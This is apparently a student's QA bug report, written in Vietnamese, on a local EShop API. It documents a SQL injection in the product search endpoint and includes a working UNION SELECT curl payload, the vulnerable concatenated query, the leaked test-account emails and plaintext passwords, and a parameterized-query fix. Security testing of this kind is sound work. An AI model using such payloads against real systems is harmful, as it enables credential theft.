# BUG-API-01 — SQL Injection nghiêm trọng trên GET /api/products?search= cho phép UNION SELECT rò rỉ toàn bộ bảng users và mật khẩu plaintext

| Thuộc tính | Giá trị |
| :--- | :--- |
| **Bug ID** | `BUG-API-01` |
| **API / Endpoint** | API 1 — GET /api/products |
| **Yêu cầu liên quan** | FR-05, SEC-05, SEC-01 |
| **Mức độ nghiêm trọng (Severity)** | **Critical** |
| **Độ ưu tiên (Priority)** | **P0** |
| **Nguồn phát hiện** | AI (classic OR) + Human-Extended (6-column UNION SELECT users dump) |
| **Test Case minh chứng chính** | `TC-PROD-39` |
| **Tất cả Test Case FAIL liên quan (5)** | `TC-PROD-21`, `TC-PROD-22`, `TC-PROD-24`, `TC-PROD-25`, `TC-PROD-39` |
| **Môi trường kiểm thử** | `http://localhost:3000` (EShop Backend `85af3ba`, Node.js + SQLite 3, Header `X-Student-Id: 23120233`) |
| **Trạng thái** | Open *(Đã xác minh lặp lại 100% qua Newman)* |

---

## 1. Mô tả & Nguyên nhân gốc (Root Cause)

`backend/server.js:144` nối chuỗi trực tiếp `req.query.search` vào câu truy vấn SQL: ``const query = `SELECT * FROM products WHERE name LIKE '%${searchQuery}%'`;`` thay vì dùng Parameterized Query (`?`). Đồng thời bảng `users` lưu mật khẩu plaintext (`SEC-01`).

## 2. Các bước tái hiện (Steps to Reproduce)

1. Khởi động EShop Backend nguyên bản (`cd backend && node server.js`) tại `http://localhost:3000`.
2. Thực thi yêu cầu sau (hoặc chạy test case `TC-PROD-39` trong bộ `EShop_HW06_23120233.postman_collection.json`):
   ```bash
   curl -i -H "X-Student-Id: 23120233" "http://localhost:3000/api/products?search=xyz%27%20UNION%20SELECT%20id%2C%20email%2C%20password%2C%20role%2C%20name%2C%201%20FROM%20users--"
   ```

## 3. Kết quả mong đợi (Expected Result)

API phải dùng Parameterized Query (`WHERE name LIKE ? ESCAPE '\\'`), coi toàn bộ chuỗi đầu vào là từ khóa literal và trả về `200 OK` với mảng rỗng `[]`, tuyệt đối không lộ dữ liệu bảng `users` (`SEC-05`, `SEC-01`, OWASP API8/SQLi).

## 4. Kết quả thực tế quan sát được (Actual Result — Từ Newman Run thật)

- **Primary Request:** `GET http://localhost:3000/api/products?search=xyz'%20UNION%20SELECT%20id%2C%20email%2C%20password%2C%20role%2C%20name%2C%201%20FROM%20users--`
- **HTTP Status:** `200 OK`
- **Content-Type:** `application/json; charset=utf-8`
- **Response Body (trích thực tế):**
  ```
  [{"id":1,"name":"admin@eshop.com","price":"Admin123!","description":"admin","imageUrl":"Admin User","category_id":1},{"id":2,"name":"test@eshop.com","price":"Test1234!","description":"user","imageUrl":"Test User","category_id":1},{"id":3,"name":"hw06_cartvalid_1796210420205_96729@eshop.com","price":"User1234!","description":"user","imageUrl":"HW06 CartValid","category_id":1},{"id":4,"name":"hw06_cartneg_1796210420376_44825@eshop.com","price":"User1234!","description":"user","imageUrl":"HW06 CartNeg","category_id":1},{"id":5,"name":"hw06_cartstate_1796210420560_98182@eshop.com","price":"User1234!","description":"user","imageUrl":"HW06 CartState","category_id":1},{"id":6,"name":"hw06_cartmerge
  ```
- **Newman Assertion thất bại:**
  - `Response is safe empty JSON array [] with no SQL/HTML leakage`: expected [ { id: 1, …(5) }, …(7) ] to have a length of +0 but got 8

## 5. Đề xuất khắc phục (Recommended Fix)

Chuyển sang truy vấn tham số hóa `db.all('SELECT * FROM products WHERE LOWER(name) LIKE ? ESCAPE "\\"', [escapedPattern], ...)`, và băm mật khẩu bằng bcrypt/argon2.

## 6. Bằng chứng chụp màn hình (Proof Screenshot)

![Bằng chứng BUG-API-01](../evidence/bugs/BUG-API-01.png)
